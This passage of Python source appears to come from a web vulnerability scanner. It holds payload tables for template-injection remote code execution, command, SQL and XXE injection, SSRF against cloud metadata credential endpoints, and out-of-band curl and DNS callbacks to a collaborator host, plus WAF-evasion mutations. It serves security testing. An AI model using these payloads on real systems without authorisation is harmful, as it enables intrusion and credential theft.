        tok = m.group(0)
        pad = len(tok) % 4
        if pad:
            tok = tok + "=" * (4 - pad)
        try:
            dec = _b64.b64decode(tok, validate=False).decode("utf-8", "replace")
        except Exception:
            continue
        if needle.search(dec):
            return dec
    return ""


def _lfi_source_candidates(url: str) -> list:
    """Likely server-side source files to disclose via php://filter — derived from the URL's own
    script name plus the usual config/bootstrap suspects. Bounded so the sweep stays cheap."""
    try:
        path = _url.urlparse(url).path
    except Exception:
        path = url or ""
    out = []
    seg = path.rsplit("/", 1)[-1]
    if seg and "." in seg:
        out.append(seg)                         # e.g. view.php
        out.append(seg.rsplit(".", 1)[0])       # e.g. view
    out += ["index.php", "index", "config.php", "config", "configuration.php", "db.php",
            "database.php", "settings.php", "wp-config.php", "../config.php", "includes/config.php"]
    seen, res = set(), []
    for c in out:
        if c and c not in seen:
            seen.add(c)
            res.append(c)
    return res[:8]

# SSTI: unique product so a natural "49" on the page can't cause a false positive.
_SSTI_PROBES = [
    ("${1337*7331}", "freemarker/mako/JSP-EL"),
    ("{{1337*7331}}", "jinja2/twig"),
    ("#{1337*7331}", "ruby/JSF-EL/thymeleaf"),
    ("<%=1337*7331%>", "erb/asp"),
    ("${{1337*7331}}", "smarty/handlebars"),
    ("%{1337*7331}", "ognl/struts2"),                 # Expression Language / OGNL
    ("@(1337*7331)", "razor"),
    ("#set($z=1337*7331)${z}", "velocity"),
    ("[[${1337*7331}]]", "thymeleaf-inline"),
    ("{@math key='x'|1337*7331}", "dustjs"),
]
_SSTI_RESULT = "9801547"          # 1337*7331 = 9801547 (must be the TRUE product, else dead check)
# NOTE: _SSTI_PROBES / _SSTI_RESULT above are the LEGACY fixed-product list, superseded by the
# multi-engine reflection-proof machinery below (the new _ssti no longer references them). They are
# retained only so any external import keeps resolving; they can be deleted once nothing else uses them.

# ── SSTI (deep, multi-engine) ────────────────────────────────────────────────
# Detection oracle: the engine evaluates arithmetic whose PRODUCT the literal payload never contains
# (reflection cannot produce it), the product is ABSENT from the baseline page, and a 2nd DISTINCT
# expression (different random factors) reproduces the behaviour. RCE oracle: a command whose OUTPUT
# cannot arise from reflection — `id` -> uid=NN(...), or `echo $((A+B))` whose SUM the literal (which
# carries only the addends A and B) can never contain.
_SSTI_ID_RE = re.compile(r"uid=\d+\([^)]+\)\s*gid=\d+\(")   # output of `id` — reflection-proof

def _ssti_nonce(seed: str) -> tuple:
    """Two 4-digit factors derived from a unique seed, so each probe's product/sum is unpredictable
    and collision-resistant against a number that merely happens to be present on the page."""
    h = int(_hashlib.sha1(seed.encode("utf-8", "ignore")).hexdigest(), 16)
    return 1000 + (h % 9000), 1000 + ((h >> 28) % 9000)

# Math-evaluation syntaxes, one per engine family. `AAA`/`BBB` are factor sentinels (chosen so they
# never collide with the template sigils `{{ }} ${ } #{ } %{ } @( ) [[ ]]`). Several engines share a
# sigil (`${...}` = Freemarker/Mako/JSP-EL/Thymeleaf) — the label is the best-effort family; the
# oracle (product present AND literal absent AND absent-from-baseline AND cross-verified) is the proof.
_SSTI_MATH = [
    ("jinja2/twig/nunjucks/pebble", "{{AAA*BBB}}"),
    ("jinja2/twig(spaced)",         "{{ AAA * BBB }}"),
    ("freemarker/mako/jsp-el",      "${AAA*BBB}"),
    ("smarty/handlebars",           "${{AAA*BBB}}"),
    ("ruby-erb/jsp-scriptlet",      "<%=AAA*BBB%>"),
    ("ognl/struts2",                "%{AAA*BBB}"),
    ("razor",                       "@(AAA*BBB)"),
    ("thymeleaf-inline",            "[[${AAA*BBB}]]"),
    ("spel/jsf-el/thymeleaf",       "#{AAA*BBB}"),
    ("smarty-native",               "{AAA*BBB}"),
    ("velocity",                    "#set($zqv=AAA*BBB)$zqv"),
]

# Per-engine RCE gadgets. `CMDCMD` is the command sentinel; CMDs are single-quote-free so they drop
# cleanly into the double-quoted string positions below. Java engines (Freemarker/Velocity/Thymeleaf)
# use OUTPUT-CAPTURING gadgets (Execute / Scanner) so the `id` oracle actually sees uid=...; PHP/Python/
# Ruby gadgets run through a shell so BOTH `id` and `echo $((A+B))` fire.
_SSTI_RCE = [
    # Jinja2 (Python) — several sandbox-escape chains so one blocked global still leaves others
    ("jinja2",   '{{cycler.__init__.__globals__.os.popen("CMDCMD").read()}}'),
    ("jinja2",   '{{lipsum.__globals__.os.popen("CMDCMD").read()}}'),
    ("jinja2",   '{{self.__init__.__globals__.__builtins__.__import__("os").popen("CMDCMD").read()}}'),
    ("jinja2",   '{{request.application.__globals__.__builtins__.__import__("os").popen("CMDCMD").read()}}'),
    ("jinja2",   '{{config.__class__.__init__.__globals__["os"].popen("CMDCMD").read()}}'),
    # Twig (PHP)
    ("twig",     '{{["CMDCMD"]|map("system")|join}}'),
    ("twig",     '{{["CMDCMD"]|filter("system")}}'),
    ("twig",     '{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("CMDCMD")}}'),
    # Smarty (PHP)
    ("smarty",   '{system("CMDCMD")}'),
    ("smarty",   '{php}system("CMDCMD");{/php}'),
    # Mako (Python)
    ("mako",     '${__import__("os").popen("CMDCMD").read()}'),
    # Ruby ERB
    ("erb",      '<%= IO.popen("CMDCMD").read %>'),
    ("erb",      '<%= `CMDCMD` %>'),
    # Freemarker (Java) — Execute returns the command output
    ("freemarker", '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("CMDCMD")}'),
    ("freemarker", '${"freemarker.template.utility.Execute"?new()("CMDCMD")}'),
    # Velocity (Java) — Scanner captures the process stdout (delimiter that won't appear => whole output)
    ("velocity", ('#set($zx="")#set($zrt=$zx.class.forName("java.lang.Runtime").getMethod('
                  '"getRuntime").invoke(null))#set($zis=$zrt.exec("CMDCMD").getInputStream())'
                  '#set($zsc=$zx.class.forName("java.util.Scanner").getConstructor('
                  '$zx.class.forName("java.io.InputStream")).newInstance($zis))$zsc.useDelimiter("ZQZQ").next()')),
    # Thymeleaf / SpEL (Java/Spring) — Scanner captures output
    ("thymeleaf", ('[[${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('
                   '"CMDCMD").getInputStream()).useDelimiter("ZQZQ").next()}]]')),
    ("spel",      ('#{new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('
                   '"CMDCMD").getInputStream()).useDelimiter("ZQZQ").next()}')),
    # Nunjucks (Node/JS)
    ("nunjucks", ('{{range.constructor("return global.process.mainModule.require(\'child_process\')'
                  '.execSync(\'CMDCMD\').toString()")()}}')),
]

# Blind SSTI (no reflected output) — engine-driven out-of-band HTTP callback via `curl CBURL`.
_SSTI_OOB = [
    '{{cycler.__init__.__globals__.os.popen("curl CBURL").read()}}',
    '{{["curl CBURL"]|map("system")|join}}',
    '{system("curl CBURL")}',
    '${__import__("os").popen("curl CBURL").read()}',
    '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("curl CBURL")}',
    '<%= IO.popen("curl CBURL").read %>',
    '#{T(java.lang.Runtime).getRuntime().exec(new String[]{"curl","CBURL"})}',
]

# server-side CODE injection (language eval sinks) — time-based blind, control(0s) vs slow(9s).
# Distinct from _cmdi (OS shell metacharacters) and _sqli (DB sleep): these hit a PHP/Ruby/Perl/
# Python eval()-style sink where the injected LANGUAGE code (not a shell command) runs.
_CODE_SLEEP = [
    # PHP/Python eval-sink sleeps only — a bare `;sleep N;` (perl/ruby/shell) is already covered by
    # _cmdi (OS command injection), so it is intentionally omitted here to avoid duplicate findings.
    ("';sleep(0);'",  "';sleep(9);'",  "php"),
    ('";sleep(0);"',  '";sleep(9);"',  "php"),
    ("'+__import__('time').sleep(0)+'", "'+__import__('time').sleep(9)+'", "python-eval"),
    ('"+__import__(\'time\').sleep(0)+"', '"+__import__(\'time\').sleep(9)+"', "python-eval"),
]

# time-based sleep payloads per DBMS / shell (used with a control differential).
_SQL_SLEEP = {
    "ctrl": ["' AND SLEEP(0)-- -", "'; WAITFOR DELAY '0:0:0'--", "' AND pg_sleep(0)-- -"],
    "slow": ["' AND SLEEP(5)-- -", "'; WAITFOR DELAY '0:0:5'--", "' AND pg_sleep(5)-- -"],
}
_CMD_TIME = [";sleep 5", "|sleep 5", "$(sleep 5)", "`sleep 5`", "& ping -n 6 127.0.0.1 &"]

# ── OS command injection (comprehensive) — payload families + reflection-proof oracles ────────
# `id` execution signature: `uid=NN(name) gid=NN(` is produced ONLY by actually running `id`; the
# `;id` payload contains no such text, so a match (absent from the base page) proves execution.
_CMDI_ID_RE = re.compile(r"uid=\d+\([^)]+\)\s*gid=\d+\(")
# Every separator / wrapper that starts (or command-substitutes) a second command — unix + windows.
_CMDI_ID_PAYLOADS = (";id", "|id", "||id", "&&id", "`id`", "$(id)", "\nid", "& id")

# Time-based blind pairs: (control≈0s, slow≈5s, label). The control cancels the endpoint's own
# latency so only the INJECTED sleep remains in the differential; ping -c/-n provides a ~5s delay
# on hosts that lack /bin/sleep (busybox) or on Windows (ping -n 6 ≈ 5s of inter-echo waits).
_CMDI_TIME_PAIRS = (
    (";sleep 0",                  ";sleep 5",                  "unix ; sleep"),
    ("|sleep 0",                  "|sleep 5",                  "unix | sleep"),
    ("&&sleep 0",                 "&&sleep 5",                 "unix && sleep"),
    ("||sleep 0",                 "||sleep 5",                 "unix || sleep"),
    ("$(sleep 0)",                "$(sleep 5)",                "unix $(sleep)"),
    ("`sleep 0`",                 "`sleep 5`",                 "unix `sleep`"),
    ("\nsleep 0",                 "\nsleep 5",                 "unix newline sleep"),
    (";ping -c 1 127.0.0.1",      ";ping -c 6 127.0.0.1",      "unix ; ping -c"),
    ("|ping -c 1 127.0.0.1",      "|ping -c 6 127.0.0.1",      "unix | ping -c"),
    ("& ping -n 1 127.0.0.1 &",   "& ping -n 6 127.0.0.1 &",   "windows & ping -n"),
    ("| ping -n 1 127.0.0.1",     "| ping -n 6 127.0.0.1",     "windows | ping -n"),
)
_CMDI_TIME_THRESH_MS = 4000   # injected sleep is 5s; require ≥4s delta over the control to beat jitter


def _cmdi_marker_payloads(pre: str, mid: str, suf: str) -> list:
    """Build in-band `echo`-marker probes. Returns (suffix, technique, reflection_proof) tuples.

    The *glued* token `pre+mid+suf` is the oracle. For the unix families it can ONLY appear contiguously
    when a shell actually ran the command: the literal payload always keeps the three tokens separated by
    `$(echo …)` / a backtick / the `echo ` keyword, so a plain reflection of the payload never yields the
    contiguous `premidsuf`. Windows cmd.exe has no `$()` substitution, so its `echo <glued>` probe is
    confirmed by the strip oracle (_cmdi_executed) instead of by construction."""
    out: list = []
    # inline command substitution — needs no separator (value lands mid-command, e.g. `ping <value>`)
    out.append((f"{pre}$(echo {mid}){suf}", "cmdsub $()", True))
    out.append((f"{pre}`echo {mid}`{suf}", "cmdsub backtick", True))
    # separator + echo, with a NESTED substitution so the glued marker is reflection-proof on unix
    for sep, label in ((";", ";"), ("|", "|"), ("||", "||"), ("&&", "&&"), ("&", "&"), ("\n", "newline")):
        out.append((f"{sep}echo {pre}$(echo {mid}){suf}", f"sep[{label}] echo", True))
    # windows cmd.exe: no $()/backtick substitution — plain echo, confirmed by the strip oracle
    for sep, label in (("&", "&"), ("&&", "&&"), ("|", "|"), ("\n", "newline")):
        out.append((f"{sep}echo {pre}{mid}{suf}", f"win-sep[{label}] echo", False))
    return out


def _cmdi_executed(text: str, forms: list, glued: str) -> bool:
    """Strip-based execution oracle for the NON-reflection-proof (windows plain-echo) marker probes.
    Remove every literal/encoded form of what we SENT from the response; if the glued marker still
    survives, it was emitted by command execution, not echoed back as part of our payload.

    The reflection of our payload can come back MIXED-encoded (e.g. a literal `&` separator but a
    `%20`/`+` space) which no single enumerated form matches, so we also strip against URL-decoded and
    HTML-unescaped views of the response. If the marker disappears under ANY of those views once the
    payload is removed, a reflection fully explains it -> NOT execution (reflection-proof)."""
    if not text or glued not in text:
        return False
    import urllib.parse as _up, html as _h
    hays = {text}
    for norm in (_up.unquote_plus, _up.unquote, _h.unescape):
        try:
            hays.add(norm(text))
            hays.add(_h.unescape(_up.unquote_plus(text)))
        except Exception:
            pass
    for hay in hays:
        for form in forms:
            if form:
                hay = hay.replace(form, "")
        if glued not in hay:
            return False          # a reflection of our payload accounts for the marker
    return True


import random as _random          # distinct markers for the UNION/OOB computed-value oracle

# ── SQLi deep-probe tables (consumed only by ActiveAuditor._sqli) ─────────────
# ERROR-BASED: bare syntax breakers PLUS DBMS-specific error-extraction payloads. Each forces a NEW
# DB error (confirmed by _SQL_ERRORS matching the response but NOT the baseline — reflection-proof,
# the literal payload never contains the error text). The extraction forms (extractvalue / CONVERT /
# CAST) additionally prove the value is parsed as SQL, not merely echoed.
_SQL_ERR_PROBES = [
    ("'",  "single-quote"),
    ("\"", "double-quote"),
    ("')", "paren-quote"),
    ("\\", "backslash"),
    ("';", "quote-semicolon"),
    ("' AND extractvalue(1,concat(0x7e,version()))-- -", "mysql-extractvalue"),
    ("' AND updatexml(1,concat(0x7e,version()),1)-- -",  "mysql-updatexml"),
    ("' AND 1=CONVERT(int,@@version)-- -",               "mssql-convert"),
    ("' AND 1=CAST((SELECT version()) AS int)-- -",      "postgres-cast"),
    ("' AND 1=(SELECT 1 FROM dual WHERE 1=CTXSYS.DRITHSX.SN(1,(SELECT user FROM dual)))-- -", "oracle-dritHSX"),
]

# TIME-BASED (statistical + proportional re-confirm): {o}=original value, {d}=delay seconds,
# {r}=random int, {k}=random pipe key. Covers MySQL/MariaDB, PostgreSQL, MSSQL, Oracle across
# string / numeric / paren / stacked contexts. The d=0 instance of each template is its OWN control
# (isolates the sleep from query-shape overhead); the engine then re-confirms with a SMALLER delay so
# the measured delay must SCALE with {d} — fixed network jitter does not scale, so it is rejected.
_SQL_TIME_TMPL = [
    ("mysql",    "string",       "{o}' AND SLEEP({d})-- -"),
    ("mysql",    "numeric",      "{o} AND SLEEP({d})-- -"),
    ("mysql",    "paren-string", "{o}') AND SLEEP({d})-- -"),
    ("mysql",    "string-subq",  "{o}' AND (SELECT 1 FROM (SELECT SLEEP({d}))x)-- -"),
    ("postgres", "string",       "{o}' AND {r}=(SELECT {r} FROM pg_sleep({d}))-- -"),
    ("postgres", "numeric",      "{o} AND {r}=(SELECT {r} FROM pg_sleep({d}))-- -"),
    ("postgres", "stacked",      "{o}'; SELECT pg_sleep({d})-- -"),
    ("mssql",    "string",       "{o}' WAITFOR DELAY '0:0:{d}'-- -"),
    ("mssql",    "numeric",      "{o} WAITFOR DELAY '0:0:{d}'-- -"),
    ("mssql",    "stacked",      "{o}'; WAITFOR DELAY '0:0:{d}'-- -"),
    ("oracle",   "string",       "{o}' AND {r}=DBMS_PIPE.RECEIVE_MESSAGE('{k}',{d})-- -"),
    ("oracle",   "numeric",      "{o} AND {r}=DBMS_PIPE.RECEIVE_MESSAGE('{k}',{d})-- -"),
]

# UNION-based contexts (suffixes appended to the original value). `1=2` suppresses the genuine row so
# only the UNION-injected row is returned. The last form omits AND for apps that already return no row.
_UNION_CTX = [
    ("string",       "' AND 1=2 UNION SELECT {cols}-- -"),
    ("numeric",      " AND 1=2 UNION SELECT {cols}-- -"),
    ("paren-string", "') AND 1=2 UNION SELECT {cols}-- -"),
    ("string-bare",  "' UNION SELECT {cols}-- -"),
]
_MAX_UNION_COLS = 10

# STACKED-QUERY in-band markers are usually swallowed (the 2nd statement returns nothing), so stacked
# support is proven via the stacked TIME templates above and the stacked OOB templates below.
# OOB / DNS exfil: DBMS-specific callbacks to a Collaborator host. {host}=bare host, {cb}=full URL.
_SQL_OOB_TMPL = [
    ("mysql-load_file-unc", "{o}' AND LOAD_FILE(CONCAT('\\\\\\\\',(SELECT version()),'.{host}\\\\a'))-- -"),
    ("mssql-xp_dirtree",    "{o}'; EXEC master..xp_dirtree '\\\\{host}\\a'-- -"),
    ("oracle-utl_http",     "{o}' AND (SELECT UTL_HTTP.REQUEST('http://{host}/') FROM dual) IS NOT NULL-- -"),
    ("oracle-utl_inaddr",   "{o}' AND (SELECT UTL_INADDR.GET_HOST_ADDRESS('{host}') FROM dual) IS NOT NULL-- -"),
    ("postgres-copy",       "{o}'; COPY (SELECT '') TO PROGRAM 'nslookup {host}'-- -"),
]

_REDIRECT_PARAMS = {"url", "next", "return", "returnurl", "return_url", "redirect", "redirecturl",
                    "redirect_uri", "dest", "destination", "goto", "continue", "returnto", "return_to",
                    "r", "u", "link", "target", "out", "view", "to", "checkout_url", "callback"}
_SSRF_PARAMS = {"url", "uri", "path", "dest", "redirect", "callback", "webhook", "image", "img", "src",
                "source", "target", "proxy", "fetch", "load", "host", "port", "to", "out", "file",
                "document", "feed", "site", "domain", "page", "link", "open", "next", "data", "reference"}
_LDAP_ERRORS = re.compile(r"javax\.naming|LDAPException|com\.sun\.jndi|Invalid DN syntax|"
                          r"supplied argument is not a valid ldap|ldap_search|"
                          r"Bad search filter|Protocol error occurred", re.IGNORECASE)
_XPATH_ERRORS = re.compile(r"XPathException|MSXML.*80004005|xmlXPathEval|Expression must evaluate to a node-set|"
                           r"SimpleXMLElement::xpath|XPath error|Error in xpath|xpath_eval", re.IGNORECASE)
# mail-context params — where a CRLF+Bcc injection could smuggle an SMTP header.
_MAIL_PARAMS = {"email", "mail", "e-mail", "to", "from", "recipient", "rcpt", "cc", "bcc", "sender",
                "reply_to", "replyto", "reply-to", "subject", "contact", "notify", "sendto"}
# XML parser errors — a structure-breaking payload that trips one means the value is embedded in a
# server-side XML document (XML injection).
_XML_ERRORS = re.compile(r"not well-formed|XML parsing error|SAXParse|xmlParseEntityRef|org\.xml\.sax|"
                         r"lxml\.etree\.XMLSyntaxError|System\.Xml\.XmlException|premature end of data|"
                         r"Opening and ending tag mismatch|expected '>'|"
                         r"error on line \d+ at column|junk after document element", re.IGNORECASE)
# Only tokens that appear in an ACTUAL metadata RESPONSE BODY — never in the request URL we inject.
# (Dropped 'computeMetadata' and 'meta-data/hostname': those are payload-URL path fragments, so a plain
# reflection of our injected URL matched them and produced phantom SSRF on every mined param.)
_SSRF_META = re.compile(r"ami-id|instance-id|iam/security-credentials|placement/availability|"
                        r"\"project(?:Id)?\"|security-credentials|accessKeyId|SecretAccessKey",
                        re.IGNORECASE)
# NoSQL (Mongo/Couch/Redis/etc.) parser/driver errors — distinct from _SQL_ERRORS so a Mongo app
# isn't mislabelled as SQL injection.
_NOSQL_ERRORS = re.compile(
    r"MongoError|MongoServerError|BSONError|CastError|E11000|"
    r"\$where|\$regex|\$gt\b|com\.mongodb|mongoose|"
    r"CouchDB|couchbase|redis\.exceptions|WRONGTYPE|"
    r"unexpected token.*JSON|SyntaxError:.*JSON\.parse|"
    r"Cannot read propert(?:y|ies).* of (?:null|undefined)", re.IGNORECASE)
# form-field names that indicate an anti-CSRF token is present on a POST form.
_CSRF_TOKEN_FIELD = re.compile(
    r"csrf|xsrf|_token\b|authenticity_token|__requestverificationtoken|nonce|anti.?forgery|"
    r"csrfmiddlewaretoken|_csrf|form_key|synchronizer", re.IGNORECASE)
# WAF/block page signatures (in addition to _BLOCK_STATUS) — used to decide when to retry a
# payload with an evasion encoding.
_WAF_SIG = re.compile(r"access denied|request (?:blocked|rejected|unsuccessful)|mod_security|modsecurity|"
                      r"web application firewall|attention required|cloudflare|incapsula|"
                      r"akamai|not acceptable|blocked by|malicious|suspicious activity", re.IGNORECASE)


def _sql_comment(s: str) -> str:
    # replace spaces with SQL inline comments — survives transport encoding and evades naive
    # "keyword + space" WAF signatures ( ' OR 1=1  ->  '/**/OR/**/1=1 ).
    return s.replace(" ", "/**/")


def _mixcase(s: str) -> str:
    # toggle case of letters — evades case-sensitive keyword blocklists (UNION -> UnIoN).
    return "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(s))


# payload MUTATIONS tried, in order, when the raw payload is WAF-blocked. These mutate the SQL text
# itself (not transport encoding, which mutate() already applies to query/body values), so they
# actually reach the database parser while dodging keyword/space signatures.
_EVASIONS = (("inline-comment", _sql_comment), ("mixed-case", _mixcase),
             ("comment+case", lambda s: _mixcase(_sql_comment(s))))
# XXE in-band proof: a local file read via an external entity that surfaces in the response.
_XXE_FILE_RE = re.compile(r"root:.*?:0:0:|daemon:.*?:/usr/sbin|\[fonts\]|\[extensions\]|"
                          r"for 16-bit app support|\[boot loader\]", re.IGNORECASE)
# A DECODED php://filter base64 blob that is server-side script source — a COMPUTED value the literal
# php://filter payload never contains, so matching it is immune to body-reflection false positives.
_XXE_PHP_SRC_RE = re.compile(r"<\?php|<\?=|\$_(?:GET|POST|REQUEST|SERVER|SESSION|COOKIE|ENV)\b|"
                             r"require(?:_once)?\s*\(|include(?:_once)?\s*\(|namespace\s+\w|"
                             r"function\s+\w+\s*\(", re.IGNORECASE)
# expect:// (or any entity that spawns a shell) → command output. uid=NNN(name) gid=NNN(name) is `id`.
_XXE_RCE_RE = re.compile(r"uid=\d+\([^)]+\)\s+gid=\d+\([^)]+\)")
# Long contiguous base64 run — a php://filter exfil blob candidate in a response body.
_XXE_B64_BLOB_RE = re.compile(r"[A-Za-z0-9+/]{40,}={0,2}")


def _xxe_b64_file_hit(resp_text: str, base_text: str, sig_re) -> str:
    """Scan a response for base64 blobs ABSENT from the base page, decode each, and return the first
    decoded chunk matching `sig_re` (e.g. PHP source or /etc/passwd). '' on no hit. Reflection-proof:
    the decoded bytes are a COMPUTED value the literal php://filter payload never carries, so a page
    that merely echoes the request body can never trip this oracle."""
    seen = 0
    for m in _XXE_B64_BLOB_RE.finditer(resp_text or ""):
        if seen > 80:
            break
        seen += 1
        blob = m.group(0)
        if blob in (base_text or ""):            # already on the base page → not our exfil
            continue
        pad = blob + "=" * (-len(blob) % 4)
        try:
            dec = _b64.b64decode(pad, validate=False).decode("utf-8", "replace")
        except Exception:
            continue
        if sig_re.search(dec):
            return dec[:400]
    return ""
# unkeyed request headers a caching layer commonly forwards to the origin but does NOT include in
# the cache key — reflecting one into a cached response is web cache poisoning.
_CACHE_HEADERS = ("X-Forwarded-Host", "X-Forwarded-Scheme", "X-Forwarded-Proto", "X-Host",
                  "X-Forwarded-Server", "X-Original-URL", "X-Rewrite-URL", "X-Forwarded-Prefix")
# object-id-looking parameter names — BOLA/IDOR candidates (adjacent id enumeration).
_ID_PARAM = re.compile(r"(?:^|_)(id|uid|guid|uuid|pid|oid|sid|rid|aid|no|num|ref|key|"
                       r"account|acct|order|user|customer|client|invoice|doc|file|record|"
                       r"item|product|profile|group|team|org|company|ticket|message|msg|"
                       r"post|comment|node|object)s?(?:_?id)?$", re.IGNORECASE)
# numeric params that are NOT object ids (pagination / sizing / dates) — excluded to cut BOLA FPs.
_NON_ID_NUMERIC = frozenset((
    "page", "offset", "limit", "size", "count", "per_page", "perpage", "page_size", "pagesize",
    "start", "skip", "top", "rows", "from", "to", "max", "min", "year", "month", "day", "qty",
    "quantity", "amount", "price", "version", "v", "ver", "width", "height", "w", "h", "zoom",
    "lat", "lng", "lon", "timestamp", "ts", "time", "step", "index", "idx", "pageno", "pagenum"))


# ── SSRF payload corpus & confirmation oracles ───────────────────────────────
def _ssrf_ip_reps(host: str = "169.254.169.254") -> list[str]:
    """Alternate textual encodings of an IPv4 literal that all resolve to the same address but defeat
    naive blocklists matching only the dotted-decimal form. Covers trailing-dot, decimal dword, single
    hex, dotted-hex, dotted-octal and IPv4-mapped IPv6 (decimal and hex)."""
    try:
        octs = [int(x) for x in host.split(".")]
        assert len(octs) == 4 and all(0 <= o < 256 for o in octs)
    except Exception:
        return [host]
    dword = (octs[0] << 24) | (octs[1] << 16) | (octs[2] << 8) | octs[3]
    return [
        host,                                          # dotted-decimal (baseline)
        host + ".",                                     # trailing dot
        str(dword),                                     # decimal dword
        "0x%08X" % dword,                               # single hex
        ".".join("0x%02X" % o for o in octs),           # dotted hex
        ".".join("0%o" % o for o in octs),              # dotted octal
        "[::ffff:%d.%d.%d.%d]" % tuple(octs),           # IPv4-mapped IPv6 (decimal)
        "[::ffff:%02x%02x:%02x%02x]" % tuple(octs),     # IPv4-mapped IPv6 (hex)
    ]


def _ssrf_strip(body: str, *payloads: str) -> str:
    """Remove the injected URL (and its common URL-encodings) from a response body, so a signature
    match is only possible on content genuinely FETCHED by the server, never on a reflection of our
    own payload. This is the core false-positive guard for every in-band SSRF oracle below."""
    hay = body or ""
    for p in payloads:
        if not p:
            continue
        for form in (p, _url.quote(p, safe=""), _url.quote(p), _url.quote_plus(p)):
            if form:
                hay = hay.replace(form, "")
    return hay


# Per-provider cloud-metadata signatures. Each matches tokens that ONLY appear in a real metadata
# response — or the metadata service's own "missing required header" error, which equally proves the
# server-side fetch reached the link-local endpoint (GCP/Azure reject header-less requests with a
# distinctive error rather than data).
_SSRF_META_AWS = re.compile(
    r"ami-id|instance-id|iam/security-credentials|placement/availability-zone|"
    r"\"AccessKeyId\"|\"SecretAccessKey\"|\"Token\"\s*:|block-device-mapping|"
    r"\"accountId\"|\"privateIp\"", re.I)
_SSRF_META_GCP = re.compile(
    r"Missing Metadata-Flavor|Metadata-Flavor:?\s*Google|numericProjectId|"
    r"\"serviceAccounts\"|oslogin|\"default\"\s*:\s*\{\s*\"aliases\"|"
    r"service-accounts/default/token", re.I)
_SSRF_META_AZURE = re.compile(
    r"\"azEnvironment\"|\"vmId\"|\"subscriptionId\"|\"resourceGroupName\"|"
    r"Required metadata header not specified|\"osProfile\"|\"vmScaleSetName\"", re.I)
_SSRF_META_ALI = re.compile(
    r"zone-id|region-id|owner-account-id|ram/security-credentials|dns-conf|instance/instance-type", re.I)

# (provider, path-after-host, signature, host). Hosts that are IPv4 literals get the full encoding
# matrix from _ssrf_ip_reps(); hostnames (metadata.google.internal) are used verbatim.
_SSRF_META_TARGETS = [
    ("AWS",     "/latest/meta-data/",                                           _SSRF_META_AWS,   "169.254.169.254"),
    ("AWS",     "/latest/meta-data/iam/security-credentials/",                  _SSRF_META_AWS,   "169.254.169.254"),
    ("AWS",     "/latest/dynamic/instance-identity/document",                   _SSRF_META_AWS,   "169.254.169.254"),
    ("GCP",     "/computeMetadata/v1/instance/service-accounts/default/token",  _SSRF_META_GCP,   "metadata.google.internal"),
    ("GCP",     "/computeMetadata/v1/",                                         _SSRF_META_GCP,   "metadata.google.internal"),
    ("Azure",   "/metadata/instance?api-version=2021-02-01",                    _SSRF_META_AZURE, "169.254.169.254"),
    ("Alibaba", "/latest/meta-data/",                                           _SSRF_META_ALI,   "100.100.100.200"),
]

# Internal-service banner signatures — a match ABSENT from the baseline and surviving reflection-strip
# means the server opened an internal socket and handed us the back-end's response.
_SSRF_BANNER = re.compile(
    r"SSH-\d\.\d|220[ -][\w.\-]+ (?:E?SMTP|FTP)|-ERR wrong number of arguments|"
    r"-NOAUTH Authentication required|-DENIED|\+PONG|redis_version:|"
    r"It looks like you are trying to access MongoDB over HTTP|mongodb://|"
    r"\"cluster_name\"\s*:\s*\"|lucene_version|"            # Elasticsearch root JSON
    r"X-Jenkins:|\"apiVersion\".*kubernetes|docker/|\"ApiVersion\"|"
    r"HTTP/1\.[01] \d{3} ", re.I | re.M)

# host:port pairs probed over the fetcher — curated, bounded set across IPv4 loopback and IPv6 [::1].
_SSRF_INTERNAL = [
    ("127.0.0.1", 6379),    # Redis
    ("127.0.0.1", 9200),    # Elasticsearch
    ("127.0.0.1", 27017),   # MongoDB
    ("127.0.0.1", 8080),    # internal HTTP / app admin
    ("127.0.0.1", 2375),    # Docker API
    ("127.0.0.1", 22),      # SSH
    ("[::1]", 80),          # IPv6 loopback HTTP
    ("[::1]", 6379),        # IPv6 loopback Redis
]

# Protocol-smuggling probes: (label, payload, signature). file:// is confirmed by local-file contents
# (_XXE_FILE_RE, reused — defined above), dict:// & gopher:// by an internal-service banner.
_SSRF_PROTO = [
    ("file",   "file:///etc/passwd",                                             _XXE_FILE_RE),
    ("file",   "file:///c:/windows/win.ini",                                     _XXE_FILE_RE),
    ("file",   "file:///proc/self/environ",                                      re.compile(r"PATH=|HOME=/|USER=", re.I)),
    ("dict",   "dict://127.0.0.1:6379/info",                                     _SSRF_BANNER),
    ("dict",   "dict://127.0.0.1:11211/stats",                                   _SSRF_BANNER),
    ("gopher", "gopher://127.0.0.1:6379/_%2A1%0d%0a%244%0d%0aINFO%0d%0a",        _SSRF_BANNER),
]


# ── SQLi deep-probe tables (consumed only by ActiveAuditor._sqli) ─────────────
# ERROR-BASED: bare syntax breakers PLUS DBMS-specific error-extraction payloads. Each forces a NEW
# DB error (confirmed by _SQL_ERRORS matching the response but NOT the baseline — reflection-proof,
# the literal payload never contains the error text). The extraction forms (extractvalue / CONVERT /
# CAST) additionally prove the value is parsed as SQL, not merely echoed.

# TIME-BASED (statistical + proportional re-confirm): {o}=original value, {d}=delay seconds,
# {r}=random int, {k}=random pipe key. Covers MySQL/MariaDB, PostgreSQL, MSSQL, Oracle across
# string / numeric / paren / stacked contexts. The d=0 instance of each template is its OWN control
# (isolates the sleep from query-shape overhead); the engine then re-confirms with a SMALLER delay so
# the measured delay must SCALE with {d} — fixed network jitter does not scale, so it is rejected.

# UNION-based contexts (suffixes appended to the original value). `1=2` suppresses the genuine row so
# only the UNION-injected row is returned. The last form omits AND for apps that already return no row.

# STACKED-QUERY in-band markers are usually swallowed (the 2nd statement returns nothing), so stacked
# support is proven via the stacked TIME templates above and the stacked OOB templates below.
# OOB / DNS exfil: DBMS-specific callbacks to a Collaborator host. {host}=bare host, {o}=original.


# ── XSS: context classification + context-specific breakout vectors ───────────
# Attributes whose value is a URI — a javascript: scheme here is XSS without any tag breakout.
_XSS_URI_ATTRS = {"href", "src", "action", "formaction", "xlink:href", "data", "poster",
                  "background", "cite", "longdesc", "usemap", "profile", "manifest",
                  "codebase", "srcdoc"}
# Tag-open / attribute-name / unquoted-value scanners for the classifier.
_XSS_TAGNAME_RE = re.compile(r"<\s*(/?)\s*([a-zA-Z][\w:-]*)")
